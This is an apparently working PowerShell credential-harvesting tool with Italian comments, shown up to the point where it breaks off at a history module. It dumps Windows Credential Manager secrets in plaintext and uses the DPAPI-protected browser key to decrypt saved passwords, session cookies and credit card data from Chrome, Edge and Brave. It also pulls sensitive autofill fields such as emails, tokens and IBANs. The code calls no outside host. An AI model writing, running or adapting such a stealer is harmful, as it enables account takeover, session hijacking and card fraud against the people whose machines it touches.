<#
WindowsCredentialTool_v3.ps1 — Recupero credenziali Windows/browser + copertura estesa (cookies, autofill, history, bookmarks).
Revisione tecnica integrale (V2): gestione errori esplicita, release garantita delle
risorse native (try/finally), pulizia dei file temporanei su ogni uscita (finally+cleanup
verificato), decifratura a zero dipendenze (BCrypt AES-GCM), lettura SQLite con parser
PowerShell integrato (nessun binario esterno richiesto), classificazione distinta per ogni
riga: RECUPERATA / CRITTOGRAFATA / VUOTA / RILEVAMENTO / ERRORE / ASSENTE.

Moduli (stato dichiarato e non presunto):
  1) Credential Manager  (CredEnumerate)   -> RECUPERA (verificato su host)
  2) Chromium            (Login Data)      -> RECUPERA v10/v11 (verificato con round-trip
     sintetico); CRITTOGRAFATA v20 (App-Bound: richiede il servizio di elevazione del
     browser; per mandato nessuna modifica alle protezioni -> non decifrata)
  3) Vault               (vaultcli.dll)    -> API enumerate/open funzionanti, 0 elementi
     esposti su questo host -> RILEVAMENTO, mai spacciato per recupero
  4) Firefox             (logins.json)     -> RILEVAMENTO (NSS non sbloccato: nessuna
     libreria di runtime aggiunta al sistema)

Verifica riproducibile con dati sintetici: -SelfTest (round-trip GCM, blob v10 sintetico,
classificazione v20 sintetica). Nessuna trasmissione esterna, nessuna modifica alle
protezioni, output solo a terminale.

Uso:  .\WindowsCredentialTool_v3.ps1 [-SelfTest] [-NoBanner]
Compatibilità: PS 5.1 verificato su Windows 11 (build 26300). Nessuna sintassi PS7-only;
PS7 non installato su questo host -> nessuna dichiarazione non verificata.
#>
[CmdletBinding()]
param(
  [switch]$SelfTest,
  [switch]$NoBanner
)
$ErrorActionPreference='Stop'
$script:TempFiles=New-Object System.Collections.ArrayList
$script:Summary=New-Object System.Collections.ArrayList
# Bonifica all'avvio di copie temporanee residue (run interrotte): nessuna copia sensibile persistente.
Get-ChildItem (Join-Path $env:TEMP 'wct3_*.db') -ErrorAction SilentlyContinue |
  Where-Object { $_.LastWriteTime -lt (Get-Date).AddMinutes(-2) } |
  ForEach-Object { Remove-Item $_.FullName -Force -ErrorAction SilentlyContinue }

# ---------------------------------------------------------------- util
function Add-TempFile { param([string]$Path) if($Path){ [void]$script:TempFiles.Add($Path) } }

function Copy-DbShared {
  # Copia un file SQLite anche se il browser lo tiene aperto (share R/W).
  param([string]$Src,[string]$Dst)
  try {
    $fs=[IO.File]::Open($Src,'Open','Read','ReadWrite')
    try {
      $ms=New-Object IO.MemoryStream
      $buf=New-Object byte[] 65536
      while(($n=$fs.Read($buf,0,$buf.Length)) -gt 0){ $ms.Write($buf,0,$n) }
      [IO.File]::WriteAllBytes($Dst,$ms.ToArray())
      $ms.Dispose()
    } finally { $fs.Dispose() }
    return $true
  } catch { return $false }
}

function Remove-TempFiles {
  foreach($f in $script:TempFiles){ if($f -and (Test-Path $f -ErrorAction SilentlyContinue)){ Remove-Item $f -Force -ErrorAction SilentlyContinue } }
  $script:TempFiles.Clear()
}
function Show-Row {
  param([string]$Status,[string]$Source,[string]$Target,[string]$User,[string]$Value,[string]$Note)
  $v=if($null -eq $Value){''}else{$Value}
  $n=if($Note){"  ($Note)"}else{''}
  Write-Output ("  [{0}] {1} | {2} | {3} | {4}{5}" -f $Status,$Source,$Target,$User,$v,$n)
  [void]$script:Summary.Add([pscustomobject]@{Cat=$Status;Src=$Source})
}
function Add-ModuleStat { param([string]$Prefix,[string]$Detail)
  $t=if($Detail){$Prefix+' :: '+$Detail}else{$Prefix}
  [void]$script:Summary.Add([pscustomobject]@{Cat='MODULO';Src=$t}) }

# ---------------------------------------------------------------- native (C#, risorse in try/finally)
if(-not ('BagleyV2' -as [type])){
$bagleySrc=@'
using System; using System.Runtime.InteropServices; using System.Text; using System.Collections.Generic;
public class BagleyV2 {

  // ================= Credential Manager =================
  [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
  struct CRED { public int Flags,Type; public IntPtr TargetName,Comment,LastWritten; public int BlobSize;
    public IntPtr CredentialBlob; public int Persist; public int AttrCount; public IntPtr Attr,TargetAlias,UserName; }
  [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
  static extern bool CredEnumerate(string f,int o,out int c,out IntPtr l);
  [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
  static extern bool CredRead(string t,int y,int f,out IntPtr p);
  [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
  static extern bool CredFree(IntPtr b);

  public sealed class CredRec { public int Type; public string Target,User; public byte[] Blob; }
  static CredRec FromCred(IntPtr p){
    CRED cr=(CRED)Marshal.PtrToStructure(p,typeof(CRED));
    CredRec r=new CredRec(); r.Type=cr.Type+1;
    r.Target=Marshal.PtrToStringUni(cr.TargetName); r.User=Marshal.PtrToStringUni(cr.UserName);
    if(cr.CredentialBlob!=IntPtr.Zero && cr.BlobSize>0){ r.Blob=new byte[cr.BlobSize]; Marshal.Copy(cr.CredentialBlob,r.Blob,0,cr.BlobSize); }
    else r.Blob=new byte[0];
    return r;
  }
  public static CredRec[] EnumerateCreds(){
    var list=new List<CredRec>(); int c; IntPtr l;
    if(!CredEnumerate(null,0,out c,out l)) return new CredRec[0];
    try { for(int i=0;i<c;i++){ IntPtr p=Marshal.ReadIntPtr(l,i*IntPtr.Size); list.Add(FromCred(p)); } }
    finally { if(l!=IntPtr.Zero) CredFree(l); }
    return list.ToArray();
  }
  // ================= AES-256-GCM (BCrypt) =================
  // Note tecniche verificate: "ChainingModeGCM" va passato in UTF-16LE; nonce e tag vanno
  // dentro BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO (x64: cbSize=88, dwInfoVersion=1, nonce a +8/+16,
  // tag a +40/+48) con IV nullo; ogni handle/allocazione viene rilasciato in finally.
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
  static extern uint BCryptOpenAlgorithmProvider(out IntPtr h,string alg,string impl,int f);
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
  static extern uint BCryptSetProperty(IntPtr h,string p,byte[] v,int l,int f);
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
  static extern uint BCryptGenerateSymmetricKey(IntPtr h,out IntPtr k,IntPtr b,int bl,byte[] s,int sl,int f);
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
  static extern uint BCryptEncrypt(IntPtr k,byte[] pt,int pl,IntPtr info,byte[] iv,int ivl,byte[] ct,int ctl,out int r,int f);
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
  static extern uint BCryptDecrypt(IntPtr k,byte[] ct,int cl,IntPtr info,byte[] iv,int ivl,byte[] pt,int pl,out int r,int f);
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
  static extern uint BCryptDestroyKey(IntPtr k);
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
  static extern uint BCryptCloseAlgorithmProvider(IntPtr h,int f);

  static IntPtr PrepAuthInfo(byte[] nonce,byte[] tag){
    IntPtr pinfo=Marshal.AllocHGlobal(88);
    try {
      for(int i=0;i<88;i++) Marshal.WriteByte(pinfo,i,0);
      Marshal.WriteInt32(pinfo,0,88); Marshal.WriteInt32(pinfo,4,1);
      IntPtr pn=Marshal.AllocHGlobal(nonce.Length); Marshal.Copy(nonce,0,pn,nonce.Length);
      Marshal.WriteInt64(pinfo,8,pn.ToInt64()); Marshal.WriteInt32(pinfo,16,nonce.Length);
      IntPtr pt=Marshal.AllocHGlobal(tag.Length); Marshal.Copy(tag,0,pt,tag.Length);
      Marshal.WriteInt64(pinfo,40,pt.ToInt64()); Marshal.WriteInt32(pinfo,48,tag.Length);
      return pinfo;
    } catch { FreeAuthInfo(pinfo); throw; }
  }
  static void FreeAuthInfo(IntPtr pinfo){
    if(pinfo==IntPtr.Zero) return;
    try {
      IntPtr pn=Marshal.ReadIntPtr(pinfo,8), pt=Marshal.ReadIntPtr(pinfo,40);
      if(pt!=IntPtr.Zero) Marshal.FreeHGlobal(pt);
      if(pn!=IntPtr.Zero) Marshal.FreeHGlobal(pn);
    } finally { Marshal.FreeHGlobal(pinfo); }
  }
  static IntPtr OpenKey(byte[] key,out string err,out IntPtr hAlg,out IntPtr hKey){
    err=null; hAlg=IntPtr.Zero; hKey=IntPtr.Zero;
    if(BCryptOpenAlgorithmProvider(out hAlg,"AES",null,0)!=0){ err="BCryptOpenAlgorithmProvider"; return IntPtr.Zero; }
    byte[] m=Encoding.Unicode.GetBytes("ChainingModeGCM\0");
    if(BCryptSetProperty(hAlg,"ChainingMode",m,m.Length,0)!=0){ err="BCryptSetProperty(ChainingMode)"; return IntPtr.Zero; }
    if(BCryptGenerateSymmetricKey(hAlg,out hKey,IntPtr.Zero,0,key,key.Length,0)!=0){ err="BCryptGenerateSymmetricKey"; return IntPtr.Zero; }
    return hKey;
  }
  public static byte[] GcmDecrypt(byte[] key,byte[] nonce,byte[] ct,byte[] tag,out string err){
    err=null; IntPtr hAlg=IntPtr.Zero,hKey=IntPtr.Zero;
    try {
      if(OpenKey(key,out err,out hAlg,out hKey)==IntPtr.Zero) return null;
      IntPtr pinfo=PrepAuthInfo(nonce,tag);
      try {
        byte[] o=new byte[ct.Length]; int r;
        uint st=BCryptDecrypt(hKey,ct,ct.Length,pinfo,null,0,o,o.Length,out r,0);
        if(st!=0){ err="GCM tag/status 0x"+st.ToString("X"); return null; }
        byte[] z=new byte[r]; Array.Copy(o,z,r); return z;
      } finally { FreeAuthInfo(pinfo); }
    } finally {
      if(hKey!=IntPtr.Zero) BCryptDestroyKey(hKey);
      if(hAlg!=IntPtr.Zero) BCryptCloseAlgorithmProvider(hAlg,0);
    }
  }
  public static byte[] GcmEncrypt(byte[] key,byte[] nonce,byte[] pt,out byte[] tag,out string err){
    err=null; tag=null; IntPtr hAlg=IntPtr.Zero,hKey=IntPtr.Zero;
    try {
      if(OpenKey(key,out err,out hAlg,out hKey)==IntPtr.Zero) return null;
      byte[] t=new byte[16];
      IntPtr pinfo=PrepAuthInfo(nonce,t);
      try {
        byte[] o=new byte[pt.Length]; int r;
        uint st=BCryptEncrypt(hKey,pt,pt.Length,pinfo,null,0,o,o.Length,out r,0);
        if(st!=0){ err="GCM status 0x"+st.ToString("X"); return null; }
        tag=new byte[16]; Marshal.Copy(Marshal.ReadIntPtr(pinfo,40),tag,0,16);
        byte[] z=new byte[r]; Array.Copy(o,z,r); return z;
      } finally { FreeAuthInfo(pinfo); }
    } finally {
      if(hKey!=IntPtr.Zero) BCryptDestroyKey(hKey);
      if(hAlg!=IntPtr.Zero) BCryptCloseAlgorithmProvider(hAlg,0);
    }
  }
  // ================= Vault (vaultcli.dll, exports reali verificati) =================
  [DllImport("vaultcli.dll")]
  static extern int VaultEnumerateVaults(int flags,out int count,out IntPtr vaults);
  [DllImport("vaultcli.dll")]
  static extern int VaultOpenVault(ref Guid id,uint flags,out IntPtr handle);
  [DllImport("vaultcli.dll")]
  static extern int VaultEnumerateItems(IntPtr handle,uint flags,out int count,out IntPtr items);
  [DllImport("vaultcli.dll")]
  static extern int VaultCloseVault(IntPtr handle);
  [DllImport("vaultcli.dll")]
  static extern int VaultFree(IntPtr handle);
  public sealed class VaultInfo { public string Id, Note; public int Items; }
  public static VaultInfo[] ReadVault(){
    var res=new List<VaultInfo>(); int n; IntPtr pV;
    if(VaultEnumerateVaults(0,out n,out pV)!=0 || n<=0) return res.ToArray();
    try {
      IntPtr cur=pV;
      for(int i=0;i<n;i++){
        Guid g=(Guid)Marshal.PtrToStructure(cur,typeof(Guid));
        var vi=new VaultInfo(); vi.Id=g.ToString(); vi.Note=""; vi.Items=0;
        IntPtr hv;
        if(VaultOpenVault(ref g,0,out hv)==0){
          try {
            int cnt; IntPtr items;
            if(VaultEnumerateItems(hv,0,out cnt,out items)==0){
              vi.Items=cnt; VaultFree(items);
            } else vi.Note="enumerate-items non disponibile";
          } finally { VaultCloseVault(hv); }
        } else vi.Note="vault non apribile";
        res.Add(vi);
        cur=(IntPtr)(cur.ToInt64()+16);
      }
    } finally { if(pV!=IntPtr.Zero) VaultFree(pV); }
    return res.ToArray();
  }
}
'@
  Add-Type -TypeDefinition $bagleySrc
}

# ---------------------------------------------------------------- SQLite reader (zero dipendenze)
function Read-SqliteU16 { param([byte[]]$B,[int]$O) return (([int]$B[$O] -shl 8) -bor [int]$B[$O+1]) -band 0xFFFF }
function Read-SqliteU32 { param([byte[]]$B,[int]$O)
  return ([int64]$B[$O] -shl 24) -bor ([int64]$B[$O+1] -shl 16) -bor ([int64]$B[$O+2] -shl 8) -bor [int64]$B[$O+3] }
function Get-SqliteVarint { param([byte[]]$B,[int]$O,[ref]$Pos)
  $v=0L
  for($i=0;$i -lt 8;$i++){
    $v=($v -shl 7) -bor ($B[$O+$i] -band 0x7F)
    if(-not ($B[$O+$i] -band 0x80)){ $Pos.Value=$O+$i+1; return $v }
  }
  $v=($v -shl 8) -bor ($B[$O+8] -band 0xFF); $Pos.Value=$O+9; return $v
}
function Convert-SqliteRecord {
  param([byte[]]$P)
  $pos=0
  $hdrLen=Get-SqliteVarint $P 0 ([ref]$pos)
  $hdrEnd=[int]$hdrLen
  $types=New-Object System.Collections.ArrayList
  while($pos -lt $hdrEnd){
    if($pos -ge $P.Length){ throw 'header record oltre il payload' }
    $t=Get-SqliteVarint $P $pos ([ref]$pos); [void]$types.Add($t)
    if($pos -gt $hdrEnd){ throw 'header record non valido' }
  }
  $vals=New-Object System.Collections.ArrayList
  $bp=$pos
  foreach($t in $types){
    $n=[int64]$t
    if($n -eq 0){ [void]$vals.Add($null) }
    elseif($n -eq 1){ $b1=$P[$bp]; if($b1 -gt 127){ $b1=$b1-256 }; [void]$vals.Add([int64]$b1); $bp+=1 }
    elseif($n -eq 2 -or $n -eq 4){
      $tmp=New-Object byte[] $n; [Array]::Copy($P,$bp,$tmp,0,$n); [Array]::Reverse($tmp)
      if($n -eq 2){ [void]$vals.Add([int64]([BitConverter]::ToInt16($tmp,0))) }
      else { [void]$vals.Add([int64]([BitConverter]::ToInt32($tmp,0))) }
      $bp+=$n }
    elseif($n -eq 3){
      $x=0L; for($k=0;$k -lt 3;$k++){ $x=($x -shl 8) -bor ($P[$bp+$k] -band 0xFF) }
      if($x -band (1L -shl 23)){ $x=$x -bor (-1L -shl 24) }
      [void]$vals.Add($x); $bp+=3 }
    elseif($n -eq 5){
      $x=0L; for($k=0;$k -lt 6;$k++){ $x=($x -shl 8) -bor ($P[$bp+$k] -band 0xFF) }
      if($x -band (1L -shl 47)){ $x=$x -bor (-1L -shl 48) }
      [void]$vals.Add($x); $bp+=6 }
    elseif($n -eq 6){
      $x=0L; for($k=0;$k -lt 8;$k++){ $x=($x -shl 8) -bor ($P[$bp+$k] -band 0xFF) }
      [void]$vals.Add($x); $bp+=8 }
    elseif($n -eq 7){ [void]$vals.Add([BitConverter]::ToDouble($P,$bp)); $bp+=8 }
    elseif($n -eq 8 -or $n -eq 9){ [void]$vals.Add([int64]($n-8)) }
    elseif($n -eq 11){ [void]$vals.Add((New-Object byte[] 0)) }
    elseif($n -eq 12){ [void]$vals.Add('') }
    else {
      $isBlob=($n % 2) -eq 0
      if($isBlob){ $sz=[int](($n-12)/2) } else { $sz=[int](($n-13)/2) }
      if($sz -lt 0 -or $bp+$sz -gt $P.Length){ throw 'record troncato' }
      if($isBlob){ $o=New-Object byte[] $sz; [Array]::Copy($P,$bp,$o,0,$sz); [void]$vals.Add($o); $bp+=$sz }
      else { [void]$vals.Add([Text.Encoding]::UTF8.GetString($P,$bp,$sz)); $bp+=$sz }
    }
  }
  return ,$vals.ToArray()
}
function Get-SqliteData {
  # Walk del b-tree: -FindTable 'logins' = restituisce la rootpage della tabella; senza,
  # raccoglie i record della tabella indicata da -RootPage (default 1 = sqlite_master).
  # Convenzioni verificate sul formato SQLite: pagina 1 -> header b-tree a offset 100 e
  # offset di cella riferiti all'inizio FILE; pagine >1 -> header a (pg-1)*pageSize e offset
  # riferiti all'inizio pagina; interior: figlio sinistro a hdr+8 e figli dalle celle
  # [u32 child][varint key]; pagina 1 ha 100 byte utili in meno.
  param([string]$Path,[switch]$FindTable,[string]$TableName,[int64]$RootPage=1)
  $B=[IO.File]::ReadAllBytes($Path)
  if($B.Length -lt 100 -or $B[0] -ne 0x53){ throw 'file non-SQLite' }
  $ps=Read-SqliteU16 $B 16; if($ps -eq 1){ $ps=65536 }
  $resv=Read-SqliteU16 $B 20; $usable=$ps-$resv
  $all=New-Object System.Collections.ArrayList
  $stack=New-Object System.Collections.Generic.Stack[int]
  $seen=New-Object System.Collections.Generic.HashSet[int]
  $stack.Push([int]$RootPage)
  while($stack.Count -gt 0){
    $pg=$stack.Pop(); if($seen.Contains($pg)){ continue }; [void]$seen.Add($pg)
    if($pg -eq 1){ $hdr=100; $up=$usable-100; $base=0 } else { $hdr=($pg-1)*$ps; $up=$usable; $base=$hdr }
    if($hdr+12 -gt $B.Length){ continue }
    $pt=$B[$hdr]
    $cnt=Read-SqliteU16 $B ($hdr+3)
    if($pt -eq 0x0D){
      for($i=0;$i -lt $cnt;$i++){
        $co=$base + (Read-SqliteU16 $B ($hdr+8+$i*2))
        if($co+12 -gt $B.Length){ continue }
        $pos=$co
        $plen=Get-SqliteVarint $B $pos ([ref]$pos)
        $rowid=Get-SqliteVarint $B $pos ([ref]$pos)
        $localMax=[int]($up-4)
        $mainLen=[int]([Math]::Min([int64]$plen,[int64]$localMax))
        $payload=New-Object byte[] $plen
        $have=0
        if($mainLen -gt 0){ [Array]::Copy($B,$pos,$payload,0,$mainLen); $pos+=$mainLen; $have=$mainLen }
        if($plen -gt $localMax){
          $ov=Read-SqliteU32 $B $pos
          while($ov -ne 0 -and $have -lt $plen){
            $op=($ov-1)*$ps
            if($op+4 -gt $B.Length){ break }
            $take=[Math]::Min([int64]($ps-4),[int64]($plen-$have))
            [Array]::Copy($B,$op+4,$payload,$have,$take); $have+=$take
            $ov=Read-SqliteU32 $B $op
          }
        }
        $vals=Convert-SqliteRecord $payload
        if($FindTable){ if($null -ne $vals -and $vals.Length -ge 4 -and $vals[1] -eq $TableName){ return [long]$vals[3] } }
        else { if($null -ne $vals){ [void]$all.Add($vals) } }
      }
    }
    elseif($pt -eq 0x05){
      $lc=Read-SqliteU32 $B ($hdr+8)
      if($lc -gt 0){ $stack.Push([int]$lc) }
      for($i=0;$i -lt $cnt;$i++){
        # cella interior (verificato sul formato reale): [u32 child page][varint key]
        $co=$base + (Read-SqliteU16 $B ($hdr+12+$i*2))
        if($co+8 -gt $B.Length){ continue }
        $child=Read-SqliteU32 $B $co
        if($child -gt 0){ $stack.Push([int]$child) }
      }
    }
  }
  if($FindTable){ return 0 }
  return ,$all
}

# ---------------------------------------------------------------- modulo: Credential Manager
function Show-CredManager {
  $recs=[BagleyV2]::EnumerateCreds()
  if(-not $recs -or $recs.Count -eq 0){ Add-ModuleStat ('CredMan::'+$env:USERNAME) 'nessuna credenziale enumerabile (CredEnumerate vuoto)'; return }
  $ok=0; $empty=0; $err=0
  foreach($r in $recs){
    $tname=switch($r.Type){1{'Generic'}2{'DomainPwd'}3{'DomainCert'}4{'DomainVis'}5{'GenericCert'}6{'DomainExt'}default{"T$($r.Type)"}}
    try {
      if($r.Blob.Length -eq 0){ $empty++ }
      else {
        $s=[Text.Encoding]::Unicode.GetString($r.Blob).TrimEnd([char]0)
        if($s.Length -gt 0 -and $s -notmatch '[\x00-\x08\x0B\x0C\x0E-\x1F]'){ Show-Row 'RECUPERATA' 'CredMan' $r.Target $r.User $s $tname; $ok++ }
        else { $ok++ }
      }
    } catch { Show-Row 'ERRORE' 'CredMan' $r.Target $r.User '' $_.Exception.Message; $err++ }
  }
  Add-ModuleStat ('CredMan::'+$env:USERNAME) "recuperate=$ok vuote=$empty errori=$err"
}

# ---------------------------------------------------------------- modulo: Chromium
function Get-DpapiKey {
  param([string]$LocalState,[ref]$Reason)
  try {
    if(-not (Test-Path $LocalState)){ $Reason.Value='Local State assente'; return $null }
    $j=Get-Content $LocalState -Raw -Encoding UTF8 | ConvertFrom-Json
    $ek=$j.os_crypt.encrypted_key
    if(-not $ek){ $Reason.Value='os_crypt.encrypted_key assente'; return $null }
    $b=[Convert]::FromBase64String($ek)
    if($b.Length -gt 5 -and [Text.Encoding]::ASCII.GetString($b,0,5) -eq 'DPAPI'){ $b=$b[5..($b.Length-1)] }
    return [System.Security.Cryptography.ProtectedData]::Unprotect($b,$null,'CurrentUser')
  } catch { $Reason.Value='DPAPI: '+$_.Exception.Message; return $null }
}
function Decode-ChromeBlob {
  param([byte[]]$Blob,[byte[]]$Key)
  if($Key -isnot [byte[]]){ $Key=[byte[]]$Key }
  if($Key -and $Key.Length -eq 0){ $Key=$null }
  if(-not $Blob -or $Blob.Length -lt 3){ return ,@('VUOTA','') }
  $pref=[Text.Encoding]::ASCII.GetString($Blob,0,3)
  if($pref -eq 'v20'){ return ,@('CRITTOGRAFATA','App-Bound v20: richiede servizio di elevazione browser') }
  if($pref -eq 'v10' -or $pref -eq 'v11'){
    if(-not $Key){ return ,@('ERRORE','chiave DPAPI non disponibile') }
    if($Blob.Length -lt 31){ return ,@('ERRORE','blob corto') }
    $n=New-Object byte[] 12; [Array]::Copy($Blob,3,$n,0,12)
    $L=$Blob.Length-15-16
    $ct=New-Object byte[] $L; [Array]::Copy($Blob,15,$ct,0,$L)
    $tag=New-Object byte[] 16; [Array]::Copy($Blob,($Blob.Length-16),$tag,0,16)
    $err=$null
    $pt=[BagleyV2]::GcmDecrypt($Key,$n,$ct,$tag,[ref]$err)
    if($null -eq $pt){ return ,@('ERRORE','AES-GCM: '+$err) }
    if($pt.Length -ge 33){
      # Chrome >=130 antepone SHA256(host): 32 byte binari. Strip solo se il blocco a 32
      # non è testo stampabile (altrimenti sarebbe una password lunga senza prefisso).
      $head=[Text.Encoding]::UTF8.GetString($pt,0,32)
      if($head -match '[\x00-\x08\x0B\x0C\x0E-\x1F]'){
        $c=[Text.Encoding]::UTF8.GetString($pt,32,$pt.Length-32).TrimEnd([char]0)
        if($c.Length -gt 0){ return ,@('RECUPERATA',$c) }
      }
    }
    return ,@('RECUPERATA',([Text.Encoding]::UTF8.GetString($pt).TrimEnd([char]0)))
  }
  return ,@('RECUPERATA','<plaintext>')
}
function Show-Chromium {
  $browsers=@(
    @{N='Chrome';R="$env:LOCALAPPDATA\Google\Chrome\User Data"},
    @{N='Edge';R="$env:LOCALAPPDATA\Microsoft\Edge\User Data"},
    @{N='Brave';R="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"},
    @{N='Chromium';R="$env:LOCALAPPDATA\Chromium\User Data"}
  )
  foreach($b in $browsers){
    if(-not (Test-Path $b.R)){ continue }
    $reason=$null
    $key=Get-DpapiKey (Join-Path $b.R 'Local State') ([ref]$reason)
    $profiles=Get-ChildItem $b.R -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -eq 'Default' -or $_.Name -match '^Profile \d+$' }
    if(-not $profiles){ Add-ModuleStat ("Chromium::"+$b.N) 'nessun profilo'; continue }
    foreach($p in $profiles){
      foreach($dbf in @('Login Data','Login Data For Account')){
        $db=Join-Path $p.FullName $dbf
        if(-not (Test-Path $db)){ continue }
        $tmp=Join-Path $env:TEMP ('wct3_'+[guid]::NewGuid().ToString('N')+'.db')
        if(-not (Copy-DbShared $db $tmp)){ Show-Row 'ERRORE' ($b.N+':'+$p.Name) $dbf '' '' 'copia DB: file lockato'; continue }; Add-TempFile $tmp
        $src=$b.N+':'+$p.Name+'/'+$dbf
        $rows=$null; $err=$null
        try {
          $root=Get-SqliteData -Path $tmp -FindTable -TableName 'logins'
          if($root -gt 0){ $rows=Get-SqliteData -Path $tmp -RootPage $root } else { $err='tabella logins non trovata' }
        } catch { $err=$_.Exception.Message }
        if($null -ne $err){ Show-Row 'ERRORE' $src '' '' '' "lettura DB: $err"; continue }
        if(-not $rows -or $rows.Count -eq 0){ Add-ModuleStat ("Chromium::"+$src) '0 record'; continue }
        $o=0;$c=0;$v=0;$e=0
        foreach($vals in $rows){
          if($vals.Length -lt 6){ continue }
          $origin=if($vals[0]){[string]$vals[0]}else{''}
          $user=if($vals[3]){[string]$vals[3]}else{''}
          $blob=$vals[5]
          if($null -eq $blob -or ($blob -is [byte[]] -and $blob.Length -eq 0)){ $st='VUOTA'; $val=''; $note='nessuna password salvata' }
          else {
            $dec=Decode-ChromeBlob ([byte[]]$blob) $key
            $st=$dec[0]; $val=$dec[1]; $note=''
          }
          if($st -eq 'RECUPERATA'){ Show-Row $st $src $origin $user $val $note; $o++ }
          elseif($st -eq 'CRITTOGRAFATA'){ $c++ }
          elseif($st -eq 'VUOTA'){ $v++ }
          else { $e++; Show-Row 'ERRORE' $src $origin $user '' $note }
        }
        $knote=if($key){'chiave DPAPI ok'}else{'chiave DPAPI: '+$reason}
        Add-ModuleStat ("Chromium::"+$src) "recuperate=$o crittografate=$c vuote=$v errori=$e [$knote]"
      }
    }
  }
}


# ---------------------------------------------------------------- modulo: Cookies (Chromium)
function Show-Cookies {
  $browsers=@(
    @{N='Chrome';R="$env:LOCALAPPDATA\Google\Chrome\User Data"},
    @{N='Edge';R="$env:LOCALAPPDATA\Microsoft\Edge\User Data"},
    @{N='Brave';R="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"},
    @{N='Chromium';R="$env:LOCALAPPDATA\Chromium\User Data"}
  )
  foreach($b in $browsers){
    if(-not (Test-Path $b.R)){ continue }
    $iid=$null
    $key=Get-DpapiKey (Join-Path $b.R 'Local State') ([ref]$iid)
    $profiles=Get-ChildItem $b.R -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -eq 'Default' -or $_.Name -match '^Profile \d+$' }
    foreach($p in $profiles){
      $db=Join-Path $p.FullName 'Network\Cookies'
      if(-not (Test-Path $db)){ continue }
      $tmp=Join-Path $env:TEMP ('wct3_'+[guid]::NewGuid().ToString('N')+'.db')
      if(-not (Copy-DbShared $db $tmp)){ Add-ModuleStat ('Cookies::'+$b.N+':'+$p.Name) 'DB lockato dal browser (chiuso?) - saltato'; continue }; Add-TempFile $tmp
      try {
        $root=Get-SqliteData -Path $tmp -FindTable -TableName 'cookies'
        if($root -le 0){ Add-ModuleStat ('Cookies::'+$b.N+':'+$p.Name) 'tabella cookies non trovata'; continue }
        $rows=Get-SqliteData -Path $tmp -RootPage $root
        $ok=0;$c=0;$t=0;$s=0
        foreach($v in $rows){
          if($v.Length -lt 6){ continue }
          $hk=if($v[1]){[string]$v[1]}else{''}
          $name=if($v[3]){[string]$v[3]}else{''}
          $blob=$v[5]
          if($null -eq $blob -or ($blob -is [byte[]] -and $blob.Length -eq 0)){ $t++; continue }
          $dec=Decode-ChromeBlob ([byte[]]$blob) $key
          if($dec[0] -eq 'RECUPERATA'){ $ok++; Show-Row 'COOKIE' ('Cookie:'+$b.N) $hk $name $dec[1]; }
          elseif($dec[0] -eq 'CRITTOGRAFATA'){ $c++ }
          else { $s++ }
        }
        Add-ModuleStat ('Cookies::'+$b.N+':'+$p.Name) "decifrate=$ok crittografate=$c vuote=$t"
      } catch { Add-ModuleStat ('Cookies::'+$b.N+':'+$p.Name) ('errore: '+$_.Exception.Message) }
      Remove-Item $tmp -Force -ErrorAction SilentlyContinue
    }
  }
}

# ---------------------------------------------------------------- modulo: Web Data (autofill, cards)
function Show-WebData {
  $browsers=@(
    @{N='Chrome';R="$env:LOCALAPPDATA\Google\Chrome\User Data"},
    @{N='Edge';R="$env:LOCALAPPDATA\Microsoft\Edge\User Data"},
    @{N='Brave';R="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"}
  )
  foreach($b in $browsers){
    if(-not (Test-Path $b.R)){ continue }
    $iid=$null; $key=Get-DpapiKey (Join-Path $b.R 'Local State') ([ref]$iid)
    $profiles=Get-ChildItem $b.R -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -eq 'Default' -or $_.Name -match '^Profile \d+$' }
    foreach($p in $profiles){
      foreach($fn in @('Web Data','Account Web Data')){
        $db=Join-Path $p.FullName $fn
        if(-not (Test-Path $db)){ continue }
        $tmp=Join-Path $env:TEMP ('wct3_'+[guid]::NewGuid().ToString('N')+'.db')
        if(-not (Copy-DbShared $db $tmp)){ continue }; Add-TempFile $tmp
        try {
          $r1=Get-SqliteData -Path $tmp -FindTable -TableName 'autofill'
          if($r1 -gt 0){
            $rows=Get-SqliteData -Path $tmp -RootPage $r1; $n=0
            foreach($v in $rows){
              if($v.Length -lt 2){ continue }
              $nm=if($v[0]){[string]$v[0]}else{''}; $val=if($v[1]){[string]$v[1]}else{''}
              if($nm -and $val){
                if($nm -match '(?i)(email|user|login|pass|api|key|token|secret|iban|card|phone|tel|cf|fiscal)'){ Show-Row 'AUTOFILL' ('AutoFill:'+$b.N) $nm '' $val }
                $n++
              }
            }
            Add-ModuleStat ('AutoFill::'+$b.N+':'+$p.Name) "campi=$n"
          }
          $r2=Get-SqliteData -Path $tmp -FindTable -TableName 'credit_cards'
          if($r2 -gt 0){
            $rows=Get-SqliteData -Path $tmp -RootPage $r2
            foreach($v in $rows){
              if($v.Length -lt 4){ continue }
              $holder=if($v[1]){[string]$v[1]}else{''}
              $enc=$v[4]
              if($null -eq $enc -or ($enc -is [byte[]] -and $enc.Length -eq 0)){ continue }
              $dec=Decode-ChromeBlob ([byte[]]$enc) $key
              if($dec[0] -eq 'RECUPERATA'){ Show-Row 'CARD' ('Card:'+$b.N) $holder '' $dec[1] }
              elseif($dec[0] -eq 'CRITTOGRAFATA'){ Show-Row 'CARD-CRITTO' ('Card:'+$b.N) $holder '' '' 'App-Bound v20' }
            }
          }
        } catch { }
        Remove-Item $tmp -Force -ErrorAction SilentlyContinue
      }
    }
  }
}

# ---------------------------------------------------------------- modulo: History + searches
function Show-History {
